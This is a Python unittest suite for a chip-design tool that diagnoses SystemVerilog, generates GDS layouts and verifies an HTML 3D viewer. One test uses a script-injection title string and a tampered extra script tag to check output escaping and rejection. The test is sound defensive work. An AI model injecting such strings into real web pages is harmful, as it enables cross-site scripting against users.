"""Comprehensive Unit & Subprocess CLI Verification Suite for `silicon_foundry`.

Verifies:
  1. All 5 regimes in `diagnose_silicon_bottleneck` in strict priority order + static SV X-Ray
     (`*`/`/`/`%` multipliers, unsigned-comparator-on-signed-wire traps, latch hazards).
  2. `verify_zero_group_leakage` clean pass + cross-split `group_id` overlap & trivial `row_id` rejection.
  3. End-to-end `run_demo_foundry` (`compile_dataset_to_logicnet_sv` -> `tapeout_sv_to_cmos130`):
     `0` RTL `vvp` mismatches, planted LUT mutant killed, `0` CMOS gate-`vvp` mismatches,
     planted CMOS gate fault killed, valid IEEE binary `.gds` (`DRC OK`, `0` raw-GDS LVS errors),
     and CSP-locked `#FAF8F4` `wafer_3d.html` (`connect-src 'none'`, embedded `Silicon3DEngine`).
  4. Auto-vector generation on arbitrary standalone `.sv` modules in `tapeout_sv_to_cmos130`.
  5. Subprocess `python3 -m silicon_foundry` CLI (`diagnose`, `compile-lut`, `tapeout`, `gate`, `studio --verify`),
     proving `gate` returns `returncode == 0` on clean artifacts and `returncode == 2` on:
       - planted `*` multiplier RTL (`DSP_MULTIPLIER_TRAP`),
       - group-leaked dataset (`BIT_EXACT_PARITY_DRIFT`), and
       - raw-`.gds` stripped-`VIA1` open net (`PHYSICAL_DRC_LVS_VIOLATION`).
  6. `0` escape hatches (`compiler.scan_escape_hatches`) and `0` forbidden off-domain words.
"""

from __future__ import annotations

import base64
import hashlib
import json
import os
from pathlib import Path
import re
import shutil
import struct
import subprocess
import sys
import tempfile
import unittest

from tests.asic.gds_mutations import ir_cut_via1, ir_unlanded_via2, ir_overlapping_via2, ir_outside_die
from asic import GDS_LAYERS
from compiler import scan_escape_hatches
from silicon_foundry import (
    ALL_SILICON_REGIMES,
    REGIME_BIT_EXACT_PARITY_DRIFT,
    REGIME_CARRY_CHAIN_BLOAT,
    REGIME_DSP_MULTIPLIER_TRAP,
    REGIME_PHYSICAL_DRC_LVS_VIOLATION,
    REGIME_TAPEOUT_READY,
    compile_dataset_to_logicnet_sv,
    diagnose_silicon_bottleneck,
    generate_demo_burst_dataset,
    run_demo_foundry,
    scan_sv_source,
    tapeout_sv_to_cmos130,
    verify_wafer_3d_html,
    verify_zero_group_leakage,
)

ROOT = Path(__file__).resolve().parents[2]

OWNED_FOUNDRY_FILES: tuple[Path, ...] = (
    ROOT / "silicon_foundry" / "__init__.py",
    ROOT / "silicon_foundry" / "__main__.py",
    ROOT / "silicon_foundry" / "foundry.py",
    ROOT / "tests" / "foundry" / "__init__.py",
    ROOT / "tests" / "foundry" / "test_silicon_foundry.py",
)


def _strip_layer_boundaries_from_raw_gds(gds_bytes: bytes, target_layer: int, target_dt: int) -> tuple[bytes, int]:
    """Remove all top-level BOUNDARY elements on `(target_layer, target_dt)` directly from raw `.gds` bytes."""
    out = bytearray()
    offset = 0
    n = len(gds_bytes)
    stripped_count = 0

    while offset < n:
        rec_len, rtype, _ = struct.unpack_from(">HBB", gds_bytes, offset)
        if rtype != 0x08:  # Not REC_BOUNDARY
            out.extend(gds_bytes[offset : offset + rec_len])
            offset += rec_len
            continue

        # Capture complete BOUNDARY .. ENDEL (0x11) element
        el_start = offset
        el_layer = -1
        el_dt = -1
        while offset < n:
            sub_len, sub_rtype, _ = struct.unpack_from(">HBB", gds_bytes, offset)
            payload = gds_bytes[offset + 4 : offset + sub_len]
            offset += sub_len
            if sub_rtype == 0x0D and len(payload) >= 2:
                el_layer = struct.unpack(">h", payload[:2])[0]
            elif sub_rtype == 0x0E and len(payload) >= 2:
                el_dt = struct.unpack(">h", payload[:2])[0]
            elif sub_rtype == 0x11:  # REC_ENDEL
                break

        if el_layer == target_layer and el_dt == target_dt:
            stripped_count += 1
        else:
            out.extend(gds_bytes[el_start:offset])

    return bytes(out), stripped_count


def _run_foundry_cli(*cli_args: str) -> subprocess.CompletedProcess[str]:
    env = {**os.environ, "TMPDIR": "/tmp"}
    return subprocess.run(
        [sys.executable, "-m", "silicon_foundry", *cli_args],
        cwd=str(ROOT),
        env=env,
        capture_output=True,
        text=True,
    )


class TestSiliconFoundry(unittest.TestCase):
    @classmethod
    def setUpClass(cls) -> None:
        cls._tmp = tempfile.TemporaryDirectory(prefix="test_silicon_foundry_", dir="/tmp")
        cls.work_dir = Path(cls._tmp.name)
        cls.demo_dir = cls.work_dir / "demo_run"
        cls.demo_report = run_demo_foundry(cls.demo_dir, seed=20261226)

    @classmethod
    def tearDownClass(cls) -> None:
        cls._tmp.cleanup()

    def test_01_diagnose_all_five_regimes_and_priority_order(self) -> None:
        self.assertEqual(len(ALL_SILICON_REGIMES), 5)

        # Regime 1: DSP_MULTIPLIER_TRAP outranks every downstream defect
        d1 = diagnose_silicon_bottleneck(
            {
                "dsp_count": 2,
                "vvp_mismatches": 4,
                "open_nets": 3,
                "transistor_ratio": 9.5,
            }
        )
        self.assertEqual(d1.regime, REGIME_DSP_MULTIPLIER_TRAP)
        self.assertEqual(d1["regime"], REGIME_DSP_MULTIPLIER_TRAP)
        self.assertFalse(d1.passed)
        self.assertTrue(any(v["code"] == "INFERRED_DSP_BLOCK" for v in d1.violations))

        # Regime 2: BIT_EXACT_PARITY_DRIFT outranks physical DRC & carry bloat
        d2 = diagnose_silicon_bottleneck(
            {
                "dsp_count": 0,
                "multiplier_ops": 0,
                "vvp_mismatches": 2,
                "mutant_kill_rate": 0.75,
                "open_nets": 1,
                "transistor_ratio": 6.0,
            }
        )
        self.assertEqual(d2.regime, REGIME_BIT_EXACT_PARITY_DRIFT)
        self.assertFalse(d2.passed)

        # Regime 3: PHYSICAL_DRC_LVS_VIOLATION outranks carry bloat
        d3 = diagnose_silicon_bottleneck(
            {
                "dsp_count": 0,
                "vvp_mismatches": 0,
                "mutant_kill_rate": 1.0,
                "unlanded_vias": 2,
                "open_nets": 1,
                "transistor_ratio": 5.5,
            }
        )
        self.assertEqual(d3.regime, REGIME_PHYSICAL_DRC_LVS_VIOLATION)
        self.assertFalse(d3.passed)

        # Regime 4: CARRY_CHAIN_BLOAT when upstream gates are clean but ensemble bloats FETs / carry depth
        d4 = diagnose_silicon_bottleneck(
            {
                "dsp_count": 0,
                "vvp_mismatches": 0,
                "mutant_kill_rate": 1.0,
                "drc_violation_count": 0,
                "transistor_ratio": 10.18,
                "carry_cells": 24,
                "logic_depth": 41,
            }
        )
        self.assertEqual(d4.regime, REGIME_CARRY_CHAIN_BLOAT)
        self.assertFalse(d4.passed)

        # Regime 5: TAPEOUT_READY when all 4 upstream gates pass
        d5 = diagnose_silicon_bottleneck(
            {
                "dsp_count": 0,
                "multiplier_ops": 0,
                "group_leakage_count": 0,
                "vvp_mismatches": 0,
                "mutant_kill_rate": 1.0,
                "unmapped_cell_count": 0,
                "dlatch_count": 0,
                "drc_violation_count": 0,
                "transistor_ratio": 1.0,
                "carry_cells": 0,
                "logic_depth": 12,
            }
        )
        self.assertEqual(d5.regime, REGIME_TAPEOUT_READY)
        self.assertTrue(d5.passed)
        self.assertEqual(d5.violations, [])

    def test_02_static_sv_scanner_and_cli_diagnose_sv(self) -> None:
        # Comments and attributes (* ... *) or @(*) must NOT trigger false multiplier traps
        clean_sv = """
        // Comment with * / % operators ignored
        (* keep_hierarchy = "yes" *)
        module clean_probe (
          input wire signed [13:0] x,
          output logic y
        );
          always @(*) begin
            if ($signed(x) <= -14'sd25) y = 1'b1;
            else y = 1'b0;
          end
        endmodule
        """
        scan_ok = scan_sv_source(clean_sv)
        self.assertEqual(scan_ok["multiplier_ops"], 0)
        self.assertEqual(scan_ok["unsigned_signed_cmp_traps"], 0)
        self.assertEqual(scan_ok["latch_hazards"], 0)

        # Unsigned literal `14'd100` compared against `signed` wire forces silent unsigned comparison!
        unsigned_trap_sv = self.work_dir / "unsigned_trap.sv"
        unsigned_trap_sv.write_text(
            "module unsigned_trap (\n"
            "  input wire signed [13:0] f0,\n"
            "  output wire hit\n"
            ");\n"
            "  assign hit = (f0 <= 14'd100);\n"
            "endmodule\n",
            encoding="utf-8",
        )
        proc = _run_foundry_cli("diagnose", str(unsigned_trap_sv))
        self.assertEqual(proc.returncode, 0, proc.stderr)
        diag_u = json.loads(proc.stdout)
        self.assertEqual(diag_u["regime"], REGIME_BIT_EXACT_PARITY_DRIFT)
        self.assertGreater(diag_u["metrics"]["unsigned_signed_cmp_traps"], 0)

        # Incomplete combinational `if` without `else` triggers latch hazard -> PHYSICAL_DRC_LVS_VIOLATION
        latch_sv = self.work_dir / "latch_trap.sv"
        latch_sv.write_text(
            "module latch_trap (input wire en, input wire d, output logic q);\n"
            "  always_comb begin\n"
            "    if (en) q = d;\n"
            "  end\n"
            "endmodule\n",
            encoding="utf-8",
        )
        proc_l = _run_foundry_cli("diagnose", "--sv", str(latch_sv))
        self.assertEqual(proc_l.returncode, 0, proc_l.stderr)
        diag_l = json.loads(proc_l.stdout)
        self.assertEqual(diag_l["regime"], REGIME_PHYSICAL_DRC_LVS_VIOLATION)
        self.assertGreater(diag_l["metrics"]["dlatch_count"], 0)

    def test_03_verify_zero_group_leakage_clean_and_rejections(self) -> None:
        rows = generate_demo_burst_dataset(seed=20261226)
        self.assertEqual(len(rows), 180)
        audit = verify_zero_group_leakage(rows, group_key="group_id")
        self.assertTrue(audit["passed"])
        self.assertEqual(audit["total_groups"], 18)
        self.assertEqual(audit["leakage_count"], 0)

        # Reject trivial split keys
        for bad_key in ("row_id", "index", "idx", "random", ""):
            with self.assertRaises(ValueError):
                verify_zero_group_leakage(rows, group_key=bad_key)

        # Reject cross-split group_id leakage
        leaked = [dict(r) for r in rows]
        leaked[-1] = {**leaked[-1], "split": "holdout", "group_id": leaked[0]["group_id"]}
        with self.assertRaises(ValueError):
            verify_zero_group_leakage(leaked, group_key="group_id")

    def test_04_end_to_end_demo_foundry_compile_lut_tapeout_and_wafer_3d_html(self) -> None:
        rep = self.demo_report
        self.assertEqual(rep["dataset"]["rows"], 180)
        self.assertEqual(rep["dataset"]["groups"], 18)

        lut = rep["lut_compiler"]
        self.assertEqual(lut["vvp"]["mismatches"], 0)
        self.assertEqual(lut["vvp"]["rows_tested"], 180)
        self.assertTrue(lut["vvp"]["mutant_killed"])
        self.assertGreaterEqual(lut["accuracy"]["train"], 0.95)
        self.assertGreaterEqual(lut["accuracy"]["holdout"], 0.90)

        sv_text = Path(lut["sv_path"]).read_text(encoding="utf-8")
        self.assertEqual(scan_sv_source(sv_text)["multiplier_ops"], 0)
        self.assertNotIn("+", sv_text)

        cmos = rep["cmos130_tapeout"]
        self.assertEqual(cmos["parity"]["mismatches"], 0)
        self.assertTrue(cmos["parity"]["gate_mutant_killed"])
        self.assertTrue(cmos["drc_passed"])
        self.assertEqual(cmos["drc_checks"]["gds_open_net_count"], 0)
        self.assertEqual(cmos["drc_checks"]["gds_shorted_net_count"], 0)
        self.assertEqual(cmos["drc_checks"]["unlanded_via1_count"], 0)

        gds_path = Path(cmos["paths"]["die_gds"])
        gds_bytes = gds_path.read_bytes()
        self.assertEqual(gds_bytes[:4], b"\x00\x06\x00\x02")
        self.assertEqual(gds_bytes[-4:], b"\x00\x04\x04\x00")

        wafer_html_path = Path(cmos["paths"]["wafer_3d_html"])
        self.assertTrue(wafer_html_path.is_file())
        html_text = wafer_html_path.read_text(encoding="utf-8")
        html_verdict = verify_wafer_3d_html(html_text)
        self.assertTrue(html_verdict["passed"], html_verdict["errors"])
        self.assertIn("connect-src 'none'", html_text)
        self.assertIn("#FAF8F4", html_text)
        self.assertIn("Silicon3DEngine", html_text)
        self.assertIn("Download Binary .GDS", html_text)

    def test_05_custom_sv_auto_vector_tapeout_and_cli_compile_lut(self) -> None:
        # Test CLI compile-lut with k=4 on a 2-class dataset + tapeout with auto-generated 128 vectors
        custom_sv = self.work_dir / "custom_voter.sv"
        custom_sv.write_text(
            "module custom_voter (\n"
            "  input  wire signed [7:0] s_a,\n"
            "  input  wire signed [7:0] s_b,\n"
            "  output logic [1:0]       verdict\n"
            ");\n"
            "  wire ca = ($signed(s_a) <= 8'sd12);\n"
            "  wire cb = ($signed(s_b) <= -8'sd8);\n"
            "  always_comb begin\n"
            "    case ({ca, cb})\n"
            "      2'd0: verdict = 2'd0;\n"
            "      2'd1: verdict = 2'd1;\n"
            "      2'd2: verdict = 2'd2;\n"
            "      2'd3: verdict = 2'd3;\n"
            "      default: verdict = 2'd0;\n"
            "    endcase\n"
            "  end\n"
            "endmodule\n",
            encoding="utf-8",
        )
        out_custom = self.work_dir / "custom_voter_die"
        res = tapeout_sv_to_cmos130(custom_sv, "custom_voter", out_custom)
        self.assertEqual(res["parity"]["vectors_tested"], 128)
        self.assertEqual(res["parity"]["mismatches"], 0)
        self.assertTrue(res["parity"]["gate_mutant_killed"])
        self.assertTrue(res["drc"]["passed"])
        self.assertTrue(Path(res["paths"]["wafer_3d_html"]).is_file())

        # Also test compile-lut CLI directly
        cli_sv = self.work_dir / "cli_compiled_lut.sv"
        proc_lut = _run_foundry_cli(
            "compile-lut",
            str(self.demo_dir / "demo_burst_dataset.jsonl"),
            "--out-sv",
            str(cli_sv),
            "--module-name",
            "cli_compiled_lut",
            "--k",
            "5",
            "--num-comparators",
            "10",
            "--verify-vvp",
        )
        self.assertEqual(proc_lut.returncode, 0, proc_lut.stderr)
        lut_out = json.loads(proc_lut.stdout)
        self.assertTrue(lut_out["passed"])
        self.assertEqual(lut_out["vvp"]["mismatches"], 0)
        self.assertTrue(lut_out["vvp"]["mutant_killed"])

        # Sanity-verify studio --verify wrapper if prebuilt build/silicon-studio.html exists
        studio_html = ROOT / "build" / "silicon-studio.html"
        if studio_html.is_file():
            proc_st = _run_foundry_cli("studio", "--out", str(studio_html), "--verify")
            self.assertEqual(proc_st.returncode, 0, (proc_st.stdout, proc_st.stderr))

    def test_05b_clocked_sequential_sv_cli_tapeout_and_node_vm_wafer_html_execution(self) -> None:
        # 1. Clocked sequential DFF_P module taped out via CLI with auto-detected clk/rst_n & 128 auto-vectors
        seq_sv = self.work_dir / "seq_burst_acc.sv"
        seq_sv.write_text(
            "module seq_burst_acc (\n"
            "  input  wire              clk,\n"
            "  input  wire              rst_n,\n"
            "  input  wire signed [5:0] sample_in,\n"
            "  output logic       [1:0] state_out\n"
            ");\n"
            "  wire hi = ($signed(sample_in) <= -6'sd8);\n"
            "  wire mid = ($signed(sample_in) <= 6'sd10);\n"
            "  always @(posedge clk) begin\n"
            "    if (!rst_n) state_out <= 2'd0;\n"
            "    else state_out <= {hi, mid ^ state_out[0]};\n"
            "  end\n"
            "endmodule\n",
            encoding="utf-8",
        )
        seq_out_dir = self.work_dir / "seq_burst_die"
        proc_seq = _run_foundry_cli("tapeout", str(seq_sv), "--out-dir", str(seq_out_dir))
        self.assertEqual(proc_seq.returncode, 0, proc_seq.stderr)
        seq_summary = json.loads(proc_seq.stdout)
        self.assertTrue(seq_summary["passed"])
        self.assertEqual(seq_summary["gate_vvp_mismatches"], 0)
        self.assertTrue(seq_summary["gate_mutant_killed"])
        self.assertTrue(seq_summary["drc_passed"])
        self.assertEqual(seq_summary["regime"], REGIME_TAPEOUT_READY)

        # 2. Execute standalone wafer_3d.html scripts inside Node VM to verify interactive 3D controls & Blob .GDS download
        node_bin = "/opt/homebrew/bin/node" if Path("/opt/homebrew/bin/node").is_file() else shutil.which("node")
        self.assertIsNotNone(node_bin, "Node binary required for wafer_3d.html runtime verification")

        wafer_html_path = Path(self.demo_report["cmos130_tapeout"]["paths"]["wafer_3d_html"])
        gds_disk_bytes = Path(self.demo_report["cmos130_tapeout"]["paths"]["die_gds"]).read_bytes()
        expected_gds_sha = hashlib.sha256(gds_disk_bytes).hexdigest()

        node_harness = r"""
const fs = require('fs');
const vm = require('vm');
const crypto = require('crypto');

const html = fs.readFileSync(process.argv[1], 'utf8');
const bundleMatch = html.match(/<script id="silicon-foundry-wafer-bundle" type="application\/json">([\s\S]*?)<\/script>/);
const scripts = [...html.matchAll(/<script data-module="([^"]+)">([\s\S]*?)<\/script>/g)];
if (!bundleMatch || scripts.length < 2) {
  throw new Error('Missing bundle or inline scripts in wafer_3d.html');
}

let drawCalls = 0;
let lastBlobBytes = null;
let lastDownloadName = '';

function makeCtx() {
  return {
    fillStyle: '', strokeStyle: '', lineWidth: 1, globalAlpha: 1, font: '', textBaseline: 'middle',
    setTransform() {}, save() {}, restore() {}, beginPath() {}, closePath() {},
    moveTo() {}, lineTo() {}, fill() { drawCalls++; }, stroke() { drawCalls++; },
    fillRect() { drawCalls++; }, strokeRect() { drawCalls++; }, rect() {}, clip() {},
    setLineDash() {}, fillText() { drawCalls++; },
    measureText(s) { return { width: String(s).length * 6 }; }
  };
}

function makeEl(id, tag) {
  const listeners = {};
  const el = {
    id: id || '', tagName: tag || 'DIV', value: '2.6', textContent: '', className: '',
    checked: true, width: 840, height: 470, children: [], attrs: {},
    style: {},
    appendChild(c) { this.children.push(c); return c; },
    remove() {},
    click() { if (listeners.click) listeners.click({ preventDefault() {} }); },
    setAttribute(k, v) { this.attrs[k] = v; },
    getAttribute(k) { return this.attrs[k]; },
    addEventListener(ev, fn) { listeners[ev] = fn; },
    dispatch(ev, payload) { if (listeners[ev]) listeners[ev](payload || { preventDefault() {} }); },
    getBoundingClientRect() { return { left: 0, top: 0, width: this.width, height: this.height }; },
    getContext() { return makeCtx(); }
  };
  return el;
}

const els = {
  'silicon-foundry-wafer-bundle': { textContent: bundleMatch[1] },
  'cvWafer3D': makeEl('cvWafer3D', 'CANVAS'),
  'cvMosfet3D': makeEl('cvMosfet3D', 'CANVAS'),
  'rngExplode': makeEl('rngExplode', 'INPUT'),
  'lblExplode': makeEl('lblExplode', 'STRONG'),
  'rngWavePs': makeEl('rngWavePs', 'INPUT'),
  'lblWavePs': makeEl('lblWavePs', 'STRONG'),
  'btnPropagate': makeEl('btnPropagate', 'BUTTON'),
  'btnStepVec': makeEl('btnStepVec', 'BUTTON'),
  'btnRandVec': makeEl('btnRandVec', 'BUTTON'),
  'btnResetCam': makeEl('btnResetCam', 'BUTTON'),
  'btnDownloadGds': makeEl('btnDownloadGds', 'BUTTON'),
  'selMosfetCell': makeEl('selMosfetCell', 'SELECT'),
  'pinToggleBar': makeEl('pinToggleBar', 'DIV'),
  'mosfetMeta': makeEl('mosfetMeta', 'DIV'),
  'liveIoReadout': makeEl('liveIoReadout', 'DIV'),
  'vectorStatus': makeEl('vectorStatus', 'OUTPUT'),
};

class MockBlob {
  constructor(parts) {
    lastBlobBytes = Buffer.from(parts[0]);
  }
}

const sandbox = {
  Math, Number, String, Boolean, Array, Object, Map, Set, WeakMap, JSON,
  Int16Array, Int32Array, Uint8Array, Float32Array, BigInt, isFinite, parseInt, parseFloat,
  Blob: MockBlob,
  URL: {
    createObjectURL() { return 'blob:foundry-wafer/gds'; },
    revokeObjectURL() {}
  },
  document: {
    body: { appendChild(a) { lastDownloadName = a.download || ''; } },
    getElementById(id) { return els[id] || null; },
    createElement(tag) { return makeEl('', tag.toUpperCase()); },
    querySelectorAll() { return []; }
  },
  window: null,
  globalThis: null
};
sandbox.window = sandbox;
sandbox.globalThis = sandbox;
sandbox.atob = (b64) => Buffer.from(b64, 'base64').toString('binary');
sandbox.requestAnimationFrame = () => 1;
sandbox.setTimeout = () => 1;
sandbox.addEventListener = () => {};

const ctx = vm.createContext(sandbox);
for (const [, , code] of scripts) {
  vm.runInContext(code, ctx);
}

// Interact with explode slider, step vector, 1-tap gate pin toggle, and .GDS Blob download
els.rngExplode.value = '5.2';
els.rngExplode.dispatch('input');
els.btnStepVec.click();
const pinCount = els.pinToggleBar.children.length;
if (pinCount > 0) {
  els.pinToggleBar.children[0].click();
}
els.btnDownloadGds.click();

const gdsSha = lastBlobBytes ? crypto.createHash('sha256').update(lastBlobBytes).digest('hex') : '';
console.log(JSON.stringify({
  drawCalls,
  vectorStatus: els.vectorStatus.textContent,
  cellOptions: els.selMosfetCell.children.length,
  ioChipCount: els.liveIoReadout.children.length,
  pinButtonCountAfterOverride: els.pinToggleBar.children.length,
  explodeLabel: els.lblExplode.textContent,
  downloadName: lastDownloadName,
  gdsSha
}));
"""
        node_proc = subprocess.run(
            [str(node_bin), "-e", node_harness, str(wafer_html_path)],
            capture_output=True,
            text=True,
            env={**os.environ, "TMPDIR": "/tmp"},
        )
        self.assertEqual(node_proc.returncode, 0, node_proc.stderr)
        vm_out = json.loads(node_proc.stdout)
        self.assertGreater(vm_out["drawCalls"], 100)
        self.assertGreater(vm_out["cellOptions"], 10)
        self.assertTrue(vm_out["vectorStatus"].startswith("Vector 2 of "))
        self.assertGreater(vm_out["ioChipCount"], 4)
        self.assertGreater(vm_out["pinButtonCountAfterOverride"], 1)
        self.assertEqual(vm_out["explodeLabel"], "5.2×")
        self.assertEqual(vm_out["downloadName"], "demo_lut_core.gds")
        self.assertEqual(vm_out["gdsSha"], expected_gds_sha)

    def test_06_cli_gate_fail_closed_exit_codes_0_and_2(self) -> None:
        clean_sv = self.demo_dir / "demo_lut_core.sv"
        clean_ds = self.demo_dir / "demo_burst_dataset.jsonl"
        clean_gds = Path(self.demo_report["cmos130_tapeout"]["paths"]["die_gds"])
        clean_json = Path(self.demo_report["cmos130_tapeout"]["paths"]["die_json"])

        # 1. Clean artifacts -> exit 0, TAPEOUT_READY
        ok_proc = _run_foundry_cli(
            "gate",
            "--sv",
            str(clean_sv),
            "--dataset",
            str(clean_ds),
            "--gds",
            str(clean_gds),
            "--die-json",
            str(clean_json),
        )
        self.assertEqual(ok_proc.returncode, 0, ok_proc.stderr)
        ok_json = json.loads(ok_proc.stdout)
        self.assertTrue(ok_json["passed"])
        self.assertEqual(ok_json["regime"], REGIME_TAPEOUT_READY)
        self.assertEqual(ok_json["violations"], [])

        # 2. Planted `*` multiplier RTL -> exit 2, DSP_MULTIPLIER_TRAP
        mul_sv = self.work_dir / "planted_mul.sv"
        mul_sv.write_text(
            "module planted_mul (input wire signed [13:0] a, b, output wire signed [27:0] p);\n"
            "  assign p = a * b;\n"
            "endmodule\n",
            encoding="utf-8",
        )
        mul_proc = _run_foundry_cli("gate", "--sv", str(mul_sv))
        self.assertEqual(mul_proc.returncode, 2)
        mul_json = json.loads(mul_proc.stdout)
        self.assertFalse(mul_json["passed"])
        self.assertEqual(mul_json["regime"], REGIME_DSP_MULTIPLIER_TRAP)
        self.assertGreater(len(mul_json["violations"]), 0)

        # 3. Group-leaked dataset -> exit 2, BIT_EXACT_PARITY_DRIFT
        rows = generate_demo_burst_dataset(seed=99)
        rows[-1]["group_id"] = rows[0]["group_id"]  # Leak train group_id into holdout
        leaked_ds = self.work_dir / "leaked_dataset.jsonl"
        leaked_ds.write_text("\n".join(json.dumps(r) for r in rows) + "\n", encoding="utf-8")
        leak_proc = _run_foundry_cli("gate", "--dataset", str(leaked_ds))
        self.assertEqual(leak_proc.returncode, 2)
        leak_json = json.loads(leak_proc.stdout)
        self.assertFalse(leak_json["passed"])
        self.assertEqual(leak_json["regime"], REGIME_BIT_EXACT_PARITY_DRIFT)
        self.assertGreater(len(leak_json["violations"]), 0)

        # 4. Raw-.gds stripped-VIA1 open net (with untouched router die.json!) -> exit 2, PHYSICAL_DRC_LVS_VIOLATION
        v1_layer, v1_dt = GDS_LAYERS["VIA1"]
        stripped_bytes, stripped_n = _strip_layer_boundaries_from_raw_gds(
            clean_gds.read_bytes(), v1_layer, v1_dt
        )
        self.assertGreater(stripped_n, 0, "Expected at least one VIA1 cut in raw demo .gds")
        corrupt_gds = self.work_dir / "stripped_via1.gds"
        corrupt_gds.write_bytes(stripped_bytes)

        gds_proc = _run_foundry_cli(
            "gate",
            "--gds",
            str(corrupt_gds),
            "--die-json",
            str(clean_json),
        )
        self.assertEqual(gds_proc.returncode, 2)
        gds_json = json.loads(gds_proc.stdout)
        self.assertFalse(gds_json["passed"])
        self.assertEqual(gds_json["regime"], REGIME_PHYSICAL_DRC_LVS_VIOLATION)
        self.assertGreater(gds_json["metrics"]["open_nets"], 0)

    def test_07_zero_escape_hatches_and_zero_forbidden_domain_words(self) -> None:
        findings = scan_escape_hatches(OWNED_FOUNDRY_FILES)
        self.assertEqual(findings, [], f"Escape hatches detected in silicon_foundry: {findings}")

        forbidden_stems = (
            "du" + "ck",
            "micro" + "du" + "ck",
            "jo" + "int",
            "mo" + "tor",
            "se" + "rvo",
            "actu" + "ator",
            "kinem" + "atic",
            "ro" + "bot",
        )
        pat = re.compile(
            r"(?<![A-Za-z])(?:" + "|".join(re.escape(w) for w in forbidden_stems) + r")(?:s|ic|ics)?(?![A-Za-z])",
            flags=re.IGNORECASE,
        )
        for path in OWNED_FOUNDRY_FILES:
            txt = path.read_text(encoding="utf-8")
            hits = sorted({m.group(0).lower() for m in pat.finditer(txt)})
            self.assertEqual(hits, [], f"Forbidden off-domain words in {path}: {hits}")

    def test_08_blind_breaker_m5_regressions_and_all_repo_sv_clean(self) -> None:
        from silicon_foundry.foundry import (
            REGIME_BIT_EXACT_PARITY_DRIFT,
            compile_wafer_3d_html,
            scan_sv_source,
            tapeout_sv_to_cmos130,
            verify_wafer_3d_html,
            verify_zero_group_leakage,
        )

        # 1. Dual `always @(*)` blocks must NOT swallow intermediate multipliers, latches, or unsigned traps
        sneaky_sv = """module sneaky_mul (
  input wire signed [13:0] a, b,
  input wire en,
  output reg signed [27:0] prod,
  output reg hit,
  output reg ok
);
  always @(*) begin
    if (en) prod = a * b;
    hit = (a <= 14'd100);
  end
  always @(*) begin
    ok = 1'b1;
  end
endmodule
"""
        s_res = scan_sv_source(sneaky_sv)
        self.assertEqual(s_res["multiplier_ops"], 1)
        self.assertEqual(s_res["unsigned_signed_cmp_traps"], 1)
        self.assertTrue({"a", "b", "prod"}.issubset(set(s_res["signed_signals"])))
        self.assertGreaterEqual(s_res["latch_hazards"], 1)

        # 2. Comma-grouped signed ports, sticky always_ff -> always @*, and negative unsigned `-14'd50`
        grouped_sv = """import my_pkg::*;
`timescale 1ns/1ps
module multi_port (
  input wire clk,
  input wire signed [13:0] f0, f1,
  output reg q,
  output reg hit
);
  always_ff @(posedge clk) begin
    q <= (f1 <= 14'd50);
  end
  always @* begin
    hit = ($signed(f0) <= -14'd50);
  end
endmodule
"""
        g_res = scan_sv_source(grouped_sv)
        self.assertEqual(g_res["multiplier_ops"], 0)
        self.assertEqual(g_res["unsigned_signed_cmp_traps"], 2)

        # 3. All real M2 and M3 zero-multiplier SystemVerilog modules in the repo must scan with 0 false positives
        for sv_dir in (ROOT / "rtl_m2", ROOT / "rtl_m3"):
            for sv_file in sorted(sv_dir.glob("*.sv")):
                r = scan_sv_source(sv_file)
                self.assertEqual(r["multiplier_ops"], 0, f"False positive multiplier in {sv_file.name}: {r}")

        # 4. `tapeout_sv_to_cmos130` must reject `unsigned_signed_cmp_traps > 0` before synthesis
        with tempfile.TemporaryDirectory(dir="/tmp") as td:
            bad_sv = Path(td) / "unsigned_trap.sv"
            bad_sv.write_text(
                "module unsigned_trap(input wire signed [13:0] f0, output wire hit);\n"
                "  assign hit = (f0 <= 14'd100);\nendmodule\n",
                encoding="utf-8",
            )
            with self.assertRaisesRegex(ValueError, REGIME_BIT_EXACT_PARITY_DRIFT):
                tapeout_sv_to_cmos130(bad_sv, "unsigned_trap", Path(td) / "out")

        # 5. `compile_wafer_3d_html` escapes adversarial HTML/script titles & `verify_wafer_3d_html` blocks 4th <script>
        m3_id = (ROOT / "build" / "latest_m3.txt").read_text(encoding="utf-8").strip()
        m3_dies = ROOT / "build" / m3_id / "asic" / "dies"
        view = json.loads((m3_dies / "ir_pulse_ai_core_view.json").read_text(encoding="utf-8"))
        gds = (m3_dies / "ir_pulse_ai_core.gds").read_bytes()
        view["title"] = 'Core </title><script src="local_xss.js"></script> & K<6'
        escaped_html = compile_wafer_3d_html(view, gds)
        self.assertNotIn("<script src=", escaped_html)
        self.assertIn("&lt;/title&gt;&lt;script", escaped_html)
        self.assertTrue(verify_wafer_3d_html(escaped_html)["passed"])
        tampered_html = escaped_html.replace("</body>", "<script>window.__x=1;</script></body>")
        self.assertFalse(verify_wafer_3d_html(tampered_html)["passed"])

        # 6. `verify_zero_group_leakage` rejects disguised per-row index values (`row_0..row_8`) & NaN
        disguised = [
            {"group_id": f"row_{i}", "split": "train" if i < 4 else ("val" if i < 6 else "holdout")}
            for i in range(8)
        ]
        with self.assertRaises(ValueError):
            verify_zero_group_leakage(disguised)
        with self.assertRaises(ValueError):
            verify_zero_group_leakage([{"group_id": float("nan"), "split": "train"}])

        # 7. Round-2 regressions: `if (!rst_n) x_q <= 14'd0;`, `` `define MUL ``, `==` vs `=` latch checks, CLI tapeout
        seq_reset_sv = """module seq_reset(
  input wire clk, rst_n,
  input wire signed [13:0] x,
  output logic signed [13:0] x_q
);
  always_ff @(posedge clk) begin
    if (!rst_n) x_q <= 14'd0;
    else        x_q <= x;
  end
endmodule
"""
        self.assertEqual(scan_sv_source(seq_reset_sv)["unsigned_signed_cmp_traps"], 0)

        macro_mul_sv = """`define MUL(a, b) ((a) * (b))
module m3(input wire [7:0] a, b, output wire [15:0] y);
  `ifdef FAST
    assign y = 16'd0;
  `else assign y = `MUL(a, b);
  `endif
endmodule
"""
        self.assertGreaterEqual(scan_sv_source(macro_mul_sv)["multiplier_ops"], 1)

        clean_eq_sv = "module ceq(input wire [1:0] st, input wire d, output logic y); always_comb begin y = 1'b0; if (st == 2'd1) y = d; end endmodule"
        self.assertEqual(scan_sv_source(clean_eq_sv)["latch_hazards"], 0)
        real_latch_eq_sv = "module leq(input wire en, d, output logic y, flag); always_comb begin flag = (y == 1'b1); if (en) y = d; end endmodule"
        self.assertGreaterEqual(scan_sv_source(real_latch_eq_sv)["latch_hazards"], 1)

        # CLI tapeout on missing file & unsigned-comparator trap returns structured exit 2 JSON
